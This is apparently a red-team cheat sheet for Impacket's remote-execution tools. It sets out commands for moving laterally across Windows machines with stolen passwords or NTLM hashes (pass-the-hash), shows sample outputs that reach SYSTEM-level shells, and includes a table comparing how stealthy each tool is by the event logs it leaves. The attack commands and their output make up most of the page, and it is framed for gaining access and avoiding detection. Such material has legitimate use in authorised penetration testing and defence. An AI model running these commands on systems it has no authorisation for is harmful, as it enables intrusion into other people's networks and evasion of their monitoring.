---
title: Impacket: Lateral movement
package: impacket
summary: Remote execution over WMI/SMB/ATSVC
tags:
  - red-team
---

# Impacket Sub-Documentation: Category 3 - Remote Execution & Lateral Movement

## 1. Overview & Scope

* **Category Focus:** Remote command execution, interactive shell generation, and lateral movement across Windows environments using standard network protocols (WMI, SMB, MSRPC, Task Scheduler).

* **Primary Objective:** Gain remote administrative access on Windows endpoints and servers using valid credentials or NTLM hashes while balancing execution stealth against shell capabilities.

* **Included Scripts:**

  * `wmiexec.py` — Command execution via Windows Management Instrumentation (WMI).

  * `psexec.py` — Service-based interactive command execution via SMB.

  * `smbexec.py` — Service execution via native MSRPC without dropping executable files.

  * `atexec.py` — Command execution via the Task Scheduler service (ATSVC interface).

## 2. Essential Parameters & Tool Reference Table

| Tool Name | Core Purpose | Key Specific Flags | Recommended Usage / Notes |
| ----- | ----- | ----- | ----- |
| `wmiexec.py` | WMI-based command execution | `-shell-type [cmd/powershell]`, `-silentcommand` | Stealthy semi-interactive shell. Does not create Windows services or write binaries to disk by default. |
| `psexec.py` | Full interactive SMB shell | `-service-name [name]` | Creates service `PSEXESVC` on target. High artifact visibility (Event ID 7045), but grants true `NT AUTHORITY\SYSTEM` shell. |
| `smbexec.py` | Native MSRPC execution | `-shell-type [cmd/powershell]` | Creates temporary service wrapper calling `cmd.exe` directly; no executable files uploaded. |
| `atexec.py` | Task Scheduler execution | `[command]` | Schedules immediate task via RPC and retrieves output. Highly useful for quick command execution. |

## 3. Practical Examples

### Example 1: Stealthy Lateral Movement via `wmiexec.py`

#### Scenario

Execute commands on target server `10.10.10.50` using domain administrative credentials without generating service creation event logs.

#### Command Input

```bash
python3 wmiexec.py target.local/administrator:AdminPass2026!@10.10.10.50 "whoami /priv"

```

#### Command Breakdown

* `wmiexec.py`: Invokes WMI-based remote execution.

* `target.local/administrator:AdminPass2026!@10.10.10.50`: Target user, domain, credentials, and IP address.

* `"whoami /priv"`: Single command passed for execution (if omitted, spawns semi-interactive shell prompt).

#### Sample Output

```text
Impacket v0.11.0 - Copyright 2023 Fortra

[*] SMBv3.00 response received from 10.10.10.50
[*] Auth process OK
[*] Executing command via WMI...
PRIVILEGES INFORMATION
----------------------
Privilege Name                  Description                    State   
=============================== ============================== ========
SeAssignPrimaryTokenPrivilege   Replace a process level token  Disabled
SeDebugPrivilege                Debug programs                 Enabled 

```

#### Output Analysis

* **Execution Method:** WMI instantiated command execution over port 135 / dynamic RPC ports.

* **Privileges Confirmed:** Command returned privilege details showing active `SeDebugPrivilege`.

### Example 2: SYSTEM-Level Shell via `psexec.py` (Pass-the-Hash)

#### Scenario

Establish a full interactive SYSTEM shell on `10.10.10.50` using an NTLM hash via Pass-the-Hash.

#### Command Input

```bash
python3 psexec.py target.local/administrator@10.10.10.50 -hashes :31d6cfe0d16ae931b73c59d7e0c089c0

```

#### Command Breakdown

* `psexec.py`: Invokes PsExec service-based execution.

* `-hashes :31d6cfe0d16ae...`: Authenticates via NTLM hash without requiring plaintext password.

#### Sample Output

```text
Impacket v0.11.0 - Copyright 2023 Fortra

[*] Requesting shares on 10.10.10.50.....
[*] Uploading file PSEXESVC.exe to ADMIN$ share...
[*] Opening SVCManager on 10.10.10.50.....
[*] Creating service PSEXESVC on 10.10.10.50.....
[*] Starting service PSEXESVC on 10.10.10.50.....
[*] Connecting to pipe \PSEXESVC
[*] Spawned interactive shell

C:\Windows\system32> whoami
nt authority\system

```

#### Output Analysis

* **Service Creation:** Dropped `PSEXESVC.exe` into `ADMIN$` share and registered Windows service.

* **Access Granted:** Successfully spawned shell operating directly under `NT AUTHORITY\SYSTEM`.

## 4. Key Considerations & Best Practices

* **OpSec & Detection Comparison:**

  | Tool | Drops Executable? | Creates Service? | Event ID Generated | Stealth Level |
  | --- | --- | --- | --- | --- |
  | `wmiexec.py` | No | No | 4688 / 4624 | High |
  | `atexec.py` | No | No (Task) | 4698 / 4702 | Medium |
  | `smbexec.py` | No | Yes | 7045 | Medium-Low |
  | `psexec.py` | **Yes** (`PSEXESVC.exe`) | **Yes** | 7045 / 4697 | Low |

* **Port Dependencies:**

  * `psexec.py` / `smbexec.py`: Requires TCP 445 (SMB).

  * `wmiexec.py`: Requires TCP 135 (RPC Endpoint Mapper) and dynamic RPC ports (TCP 49152-65535).

  * `atexec.py`: Requires TCP 445 / MSRPC.

## 5. Quick Cheat Sheet

```bash
# 1. WMI Semi-Interactive Shell (Recommended for Stealth)
python3 wmiexec.py domain/user:password@10.10.10.50

# 2. Interactive SYSTEM Shell via Pass-the-Hash
python3 psexec.py domain/user@10.10.10.50 -hashes :NTLM_HASH

# 3. Native MSRPC Command Execution
python3 smbexec.py domain/user:password@10.10.10.50

# 4. Task Scheduler Single Command Execution
python3 atexec.py domain/user:password@10.10.10.50 "ping 10.10.10.1"

# 5. WMI Shell with Custom Executable / PowerShell Output
python3 wmiexec.py domain/user:password@10.10.10.50 -shell-type powershell

```
